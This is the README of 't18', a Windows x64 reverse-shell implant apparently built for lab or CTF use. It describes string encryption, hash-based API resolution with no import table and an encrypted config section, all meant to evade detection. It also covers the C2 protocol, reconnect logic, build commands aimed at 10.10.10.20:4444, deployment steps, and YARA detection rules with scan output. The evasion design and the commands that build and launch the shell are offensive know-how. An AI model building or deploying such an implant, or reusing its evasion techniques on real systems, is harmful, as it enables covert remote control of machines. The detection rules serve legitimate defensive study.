# t18 — Windows x64 evasion-focused reverse shell (authorized isolated-lab build)

A t01-equivalent reverse shell rebuilt as a **freestanding Windows x64 PE in C++**
with three evasion layers: per-string XOR, dynamic API resolution with no import
table, and a compressed+encrypted custom PE section. It has a framed reverse
shell, heartbeat, jittered reconnect, and a file/frame kill switch.

Assumed to run only inside a disposable lab VM or CTF range. The binary is not
executed against the default target by any script here; all demos bind to
`127.0.0.1`.

## Files

| Path | Purpose |
|---|---|
| `src/t18.cpp` | The agent. Single translation unit, no CRT, no STL. |
| `src/gen_blob.h` | Generated: XOR-encrypted, LZSS-compressed config in `.t18cfg`. |
| `src/gen_strings.h` | Generated: per-string XOR ciphertext + FNV-1a hash constants. |
| `tools/gen_artifacts.py` | Generates both headers. Fresh random keys every run. |
| `build.sh` | Builds `build/t18.exe` (stripped) and `build/t18_dbg.exe` (symbols). |
| `test/c2.py` | Loopback harness: full / filekill / backoffkill / hold scenarios. |
| `test/run_demo.sh` | Build + four scenarios + YARA static/memory scans, writes `demo/`. |
| `yara/t18_detect.yar` | Detection rules for this implementation (file + process memory). |
| `demo/` | Captured evidence from the last successful run (logs, YARA output). |

## Build

Dependencies: `x86_64-w64-mingw32-g++`, `python3`. `wine` and `yara` are only
needed to reproduce the local loopback demo.

```sh
./build.sh                          # default target 10.10.10.20:4444
HOST=127.0.0.1 PORT=4445 ./build.sh # bake a loopback config instead
```

`build.sh` runs the generator (new random keys each time), compiles with
`-nostdlib -nostartfiles -nodefaultlibs -ffreestanding -fno-exceptions -fno-rtti
-fno-stack-protector -mno-stack-arg-probe -Wl,--entry,t18_entry
-Wl,--subsystem,windows`, then strips the shipped copy.

Characteristics of the produced PE:

```
size     11264 bytes
sections .text .data .rdata .t18cfg .bss .idata .reloc
.t18cfg  0x200 bytes, entropy ~7.5
.idata   0x14 bytes, one all-zero import descriptor: zero imported DLLs/functions
entry    t18_entry (custom, no CRT startup)
```

The `.idata` section the linker emits contains only the terminating zero
descriptor. `objdump -p build/t18.exe` shows one zeroed row and no DLL name.

## Evasion implemented

### 1. Per-string XOR, decrypted at runtime

`tools/gen_artifacts.py` keeps 37 sensitive literals (API names, `kernel32.dll`,
`ws2_32.dll`, `advapi32.dll`, `cmd.exe /Q /K`, marker filenames) as single-byte
XOR ciphertext in `.rdata` with a **per-build random key per string**. At startup
`decrypt_strings()` writes the plaintext into `g_strpool` in `.bss`; every
resolution and call site reads from that pool.

Nothing sensitive appears in the file: `grep -c` for `CreateProcessA`,
`ws2_32.dll`, `cmd.exe`, `kernel32.dll`, `LdrGetProcedureAddress` all return 0.

### 2. Dynamic API resolution, no static IAT

1. Read the PEB via `gs:[0x60]`, walk `InMemoryOrderModuleList`.
2. Identify `ntdll.dll` by FNV-1a hash of its lowercased `BaseDllName` (name
   never appears as a string).
3. Parse ntdll's export directory and resolve `LdrLoadDll` and
   `LdrGetProcedureAddress` by export-name hash.
4. `LdrLoadDll` loads `kernel32.dll`, `ws2_32.dll`, `advapi32.dll` using
   decrypted names.
5. Resolve 30 Win32/ws2_32 functions with `LdrGetProcedureAddress`, which also
   handles forwarded exports (`GetUserNameA` lives in advapi32, not kernel32).

No `GetProcAddress`/`LoadLibraryA` import, no CRT import, no imphash material.

### 3. Custom section + compression

The config (host, port, heartbeat, reconnect/jitter plus a 1 KiB build-note
field) is serialized to 1059 bytes, **LZSS-compressed to 207 bytes (ratio 0.20)**,
padded with random bytes to a 512-byte file-alignment unit, then XOR-encrypted
with a per-build 32-bit key and emitted into a non-standard section `.t18cfg`.

At runtime the agent parses its **own PE headers**, finds the section by hashing
the 8-byte section name (so the literal name is not in `.text`), XOR-decrypts,
verifies the length, and LZSS-decompresses into RAM. A direct-symbol fallback
exists, but the normal path is the PE self-parse. The section's raw data is
uniformly high entropy (7.5), with no zero tail.

UPX was not used (not installed); section compression is the implemented variant.

## Behavior inventory

| Category | Detail |
|---|---|
| **Files written** | Only `%TEMP%\t18.log` when `-v` is passed (append mode, test only). No other writes. |
| **Files read** | `%TEMP%\t18.kill` existence via `GetFileAttributesA`, every ≤1 s in-session and every 100 ms during reconnect backoff. |
| **Network — outbound** | IPv4 TCP `connect()` to the configured host:port. Default `10.10.10.20:4444`; CLI `-t`/`-p` override for lab use. Literal IPv4 only (no DNS). |
| **Network — framing** | `[1 byte type][4 bytes BE length][payload]`. Agent→C2: `I` info (once per connection), `D` shell output, `H` heartbeat. C2→agent: `D` stdin bytes, `X` drop session, `K` kill. |
| **Heartbeat** | `H` frame every 30 s by default (`-i N` seconds for tests). Send failure tears down the session. |
| **Reconnect** | On connect failure/session death: sleep 2000 ms ± 500 ms (uniform 1500–2500 via `GetTickCount`), retry forever. Sleep is sliced at 100 ms for kill-switch latency. |
| **Child process** | `CreateProcessA("cmd.exe /Q /K")` with stdin/stdout/stderr redirected to anonymous pipes, `CREATE_NO_WINDOW`. On session end the child is terminated and reaped; no orphans. |
| **Socket options** | Non-blocking connect with a 5 s timeout, socket handle marked non-inheritable. |
| **Privileges** | Runs as the launching user. No escalation, no token tricks. |
| **Persistence** | **None.** No registry, service, scheduled task, startup folder, or self-copy. |
| **Limits** | Inbound frame ≤ 65536 bytes (70 KB reader buffer), shell output chunked at 4 KB, info string ≤ 256 bytes. |
| **Kill switch** | `K` frame or presence of `%TEMP%\t18.kill` (fallback `C:\Windows\Temp\`). Terminates the shell and exits 0. Latency ≤ ~1 s in-session, ≤ 100 ms mid-backoff; a kill cannot interrupt the ≤ 5 s connect attempt. |

## Protocol

| Type | Direction | Payload |
|---|---|---|
| `I` (0x49) | agent → C2 | `t18 host=<name> user=<name> pid=<n> arch=x64` |
| `D` (0x44) | both | raw shell bytes |
| `H` (0x48) | agent → C2 | empty |
| `X` (0x58) | C2 → agent | empty; drop session, reconnect |
| `K` (0x4b) | C2 → agent | empty; kill switch |

## Kill switch and cleanup

Kill switch (either works):

```bat
echo x > "%TEMP%\t18.kill"      :: file, agent exits 0 within ~1 s
:: or send a K frame on an established channel
```

Full cleanup inside the lab VM:

```bat
taskkill /F /IM t18.exe
del "%TEMP%\t18.kill"
del "%TEMP%\t18.log"
del t18.exe
```

There is no persistence to remove. After a run, verify no listener/connection
remains and no `t18.*` files are left in `%TEMP%`.

## Detection surface checklist

### By technique

| Technique | Evades | Does **not** evade |
|---|---|---|
| Per-string XOR | File signatures, string/API-name YARA, static config extraction, imphash-style matching | Memory scanning (plaintext exists in `.bss`), behavior, entropy heuristics |
| Dynamic API resolution | Import-table heuristics, IAT signatures, "suspicious API import" rules, CRT fingerprints | Runtime API telemetry (ETW/userland hooks), image-load events (ws2_32/advapi32), PEB-walk heuristics, structural YARA |
| `.t18cfg` compression + XOR | Static config extraction, plaintext host/port, packer signatures tied to UPX | Section-name rule, entropy heuristic, non-standard-section heuristic, memory dump, sandbox detonation |
| Freestanding/no CRT | CRT import rules, some emulators, size-based triage | PE structure analysis, behavior |

### By detection class

| Class | Outcome |
|---|---|
| **File signature (hash)** | Build-unique. `build.sh` rotates keys, so hashes differ per build; only structural rules survive. |
| **Static heuristics** | Partially evaded. Import heuristics fail; entropy + custom section + no imports are strong signals. |
| **Behavior** | Not evaded. `cmd.exe` child with redirected pipes, outbound TCP, 30 s beacon cadence, periodic temp-path stat. |
| **Memory** | Not evaded. `CreateProcessA`, `cmd.exe /Q /K`, `t18.kill`, config host are all plaintext after startup. |
| **Cloud sandbox** | Not evaded after detonation; static verdict may be inconclusive. |
| **Network IDS** | Not evaded. Fixed 5-byte framing, plaintext, 30 s beacon, reverse-shell traffic. |
| **EDR kernel callbacks / ETW** | Not evaded: process creation, image load, TCP connect are all visible. |
| **Host firewall / egress control** | Not evaded; blocks the connect. |

### What this build does not attempt

No anti-debug, sandbox/VM checks, sleep patching, process injection, syscall
unhooking, AMSI bypass (not applicable to cmd.exe), code signing, TLS, domain
fronting, or persistence. It is x64-only and connects to one literal IPv4
address. A defender with behavior monitoring, memory scanning, or egress logging
will see it regardless of the static layers.

## YARA rules — `yara/t18_detect.yar`

Run against the file:

```sh
yara -w -s yara/t18_detect.yar build/t18.exe
```

Run the memory rule against a live process (YARA accepts a PID target):

```sh
yara -w -s -i T18_Memory_Decrypted yara/t18_detect.yar <pid>
```

| Rule | Catches | File | Memory |
|---|---|---|---|
| `T18_Section_Marker` | `.t18cfg` in the section table | hit | n/a |
| `T18_No_Import_Table` | no kernel32/ntdll/CRT imports, few sections | hit | n/a |
| `T18_Encrypted_Config` | `.t18cfg` raw-data entropy ≥ 7.0 | hit (7.5) | n/a |
| `T18_Plaintext_Debug` | unencrypted debug/protocol literals | hit | n/a |
| `T18_Hash_Resolver_Stub` | FNV-1a prime immediate `93 01 00 01` + no kernel32 import | hit (3 sites) | n/a |
| `T18_Cli_Residual` | plaintext `-t -p -i -v` next to `.t18cfg` | hit | n/a |
| `T18_Memory_Decrypted` | decrypted shell/kill strings unique to t18 | **no hit** | hit |

The memory rule deliberately avoids API names: `CreateProcessA` and friends are
present in every mapped kernel32/ntdll export table, so matching them fires on
unrelated processes. It requires two of `cmd.exe /Q /K`, `t18.kill`, `t18: `,
`10.10.10.20`.

Captured static output (`demo/yara_static.txt`):

```
T18_Section_Marker build/t18.exe
T18_No_Import_Table build/t18.exe
T18_Encrypted_Config build/t18.exe
T18_Plaintext_Debug build/t18.exe
0x2023:$s1: t18:
0x2099:$s2: connect failed
0x203c:$s3: kill switch (
0x204f:$s3: kill switch (
0x20a8:$s3: kill switch (
0x20c9:$s4: session end
0x2029:$s5: shell spawn failed
0x207c:$s6: C:\Windows\Temp\
0x2000:$s7: t18 host=
T18_Hash_Resolver_Stub build/t18.exe
0xa37:$fnv: 93 01 00 01
0xf23:$fnv: 93 01 00 01
0x15cb:$fnv: 93 01 00 01
T18_Cli_Residual build/t18.exe
0x2073:$t: -t
0x2076:$p: -p
0x2079:$i: -i
0x2070:$v: -v
```

Captured live-process scan (`demo/yara_memory.txt`):

```
T18_Memory_Decrypted 73123
0x31da30:$a1: cmd.exe /Q /K
0x140018ee0:$a1: cmd.exe /Q /K
0x96d46182:$a2: t18.kill
0x1400182d3:$a2: t18.kill
0x140018f40:$a2: t18.kill
0x140004023:$a3: t18:
0x140018576:$a4: 10.10.10.20
```

`0x140018...` hits are the agent image's `.bss` string pool; `0x31da30` /
`0x96d...` are heap copies (process command line and config). The same rule
against the file produces no output (`demo/yara_memory_on_file.txt` is empty),
which is the expected static-vs-memory split.

## Local self-test (this repository)

Environment used: Ubuntu 22.04, `x86_64-w64-mingw32-g++` (GCC 10-win32),
`wine 6.0.3`, `yara 4.1.3`, Python 3.10. All traffic is loopback.

```sh
./test/run_demo.sh
```

It builds, initializes a Wine prefix, then runs:

1. **full** — connection + `INFO`, `echo T18_SHELL_OK` through the reverse
   shell, two heartbeats at 2 s (`-i 2`), forced drop and reconnect, shell on the
   second connection, in-band `K`.
2. **filekill** — session established, `%TEMP%\t18.kill` created, channel closes.
3. **backoffkill** — connection dropped, kill file created 0.5 s later while the
   agent is in reconnect backoff; no reconnect occurs.
4. **hold + YARA** — session held for 4 s, the real Wine process is identified by
   its `/proc/<pid>/maps` entry for `t18.exe`, memory is scanned with YARA; then
   the kill file ends the run.
5. Static YARA scan of `build/t18.exe` and a plaintext-API residue check.

Captured results (`demo/`):

```
full:        agent_rc=0 c2_rc=0    8/8 checks
filekill:    agent_rc=0 c2_rc=0    3/3 checks   (kill latency 0.96 s)
backoffkill: agent_rc=0 c2_rc=0    2/2 checks   (no reconnect)
memory:      T18_Memory_Decrypted fired; same rule on file did not
static:      all six expected file rules fired
DEMO: PASS
```

Plaintext API residue check (`demo/plaintext_api_check.txt`):

```
CreateProcessA           0
ws2_32.dll               0
cmd.exe                  0
kernel32.dll             0
LdrGetProcedureAddress   0
GetUserNameA             0
```

Manual loopback run:

```sh
# terminal 1
python3 -I test/c2.py --port 4445 --scenario full
# terminal 2
WINEPREFIX=/tmp/t18-wineprefix WINEDEBUG=-all \
  /usr/lib/wine/wine64 'Z:\path\to\build\t18.exe' \
  -v -t 127.0.0.1 -p 4445 -i 2
```

`-v` writes the state log to `%TEMP%\t18.log`. `-i` exists only to shorten the
heartbeat for tests; the compiled default is 30 s.

## Deploying to an isolated VM

1. **Snapshot the VM first.** Use a host-only or NAT network with no route to
   production; confirm the C2 listener is on a lab address.
2. Build with the intended lab target, or pass it on the command line:
   ```sh
   HOST=192.168.56.10 PORT=4444 ./build.sh
   ```
3. Copy `build/t18.exe` into the VM (shared folder / SCP). Verify the SHA-256 on
   both sides (`sha256sum build/t18.exe`).
4. On the VM, start the listener on the lab host and run:
   ```bat
   t18.exe -t 192.168.56.10 -p 4444
   ```
   Expect the C2 to log `INFO: t18 host=... user=... pid=...` within seconds and
   an `H` frame every 30 s.
5. Exercise the shell: send a `D` frame containing `whoami\r\n`; output returns
   as `D` frames.
6. Test the kill switch: `echo x > "%TEMP%\t18.kill"`; the process exits 0
   within ~1 s and the `cmd.exe` child disappears.
7. Clean up per the kill-switch section; remove the binary and the log if `-v`
   was used. No persistence was installed.
8. Revert the snapshot if the run was destructive.

## Design notes

- **Freestanding C++** keeps the import table empty and the binary small. The
  only CRT-like functions (`memcpy`, `memmove`, `memset`, `strlen`) are local
  definitions; the build uses `-fno-builtin` so they are not re-expanded.
- **ntdll instead of kernel32 for resolution** avoids the forwarding problem:
  `LdrGetProcedureAddress` follows forwarders, which matters for functions such
  as `GetUserNameA` (advapi32). Finding ntdll still requires only a PEB walk.
- **128-byte stack frames are avoided** with `-mno-stack-arg-probe`; the largest
  fixed buffers are statics, not stack locals.
- **Section lookup by name hash** means the literal `.t18cfg` does not appear in
  code; it is unavoidable in the PE section table, which is exactly what the
  defender-side rule keys on.
- **Config padding** exists to keep the section raw data uniformly random; the
  decompressor stops at the stored raw length and ignores it.
- **`-t/-p/-i/-v` are plaintext** by design (test convenience); they are listed
  as a residual and caught by `T18_Cli_Residual`.

## Caveat

For isolated lab/CTF use only; confirm authorization before running. The default
target is `10.10.10.20:4444` — override or rebuild for your range. The agent
creates an outbound connection, a `cmd.exe` child, and (with `-v`) a temp log;
it installs no persistence.
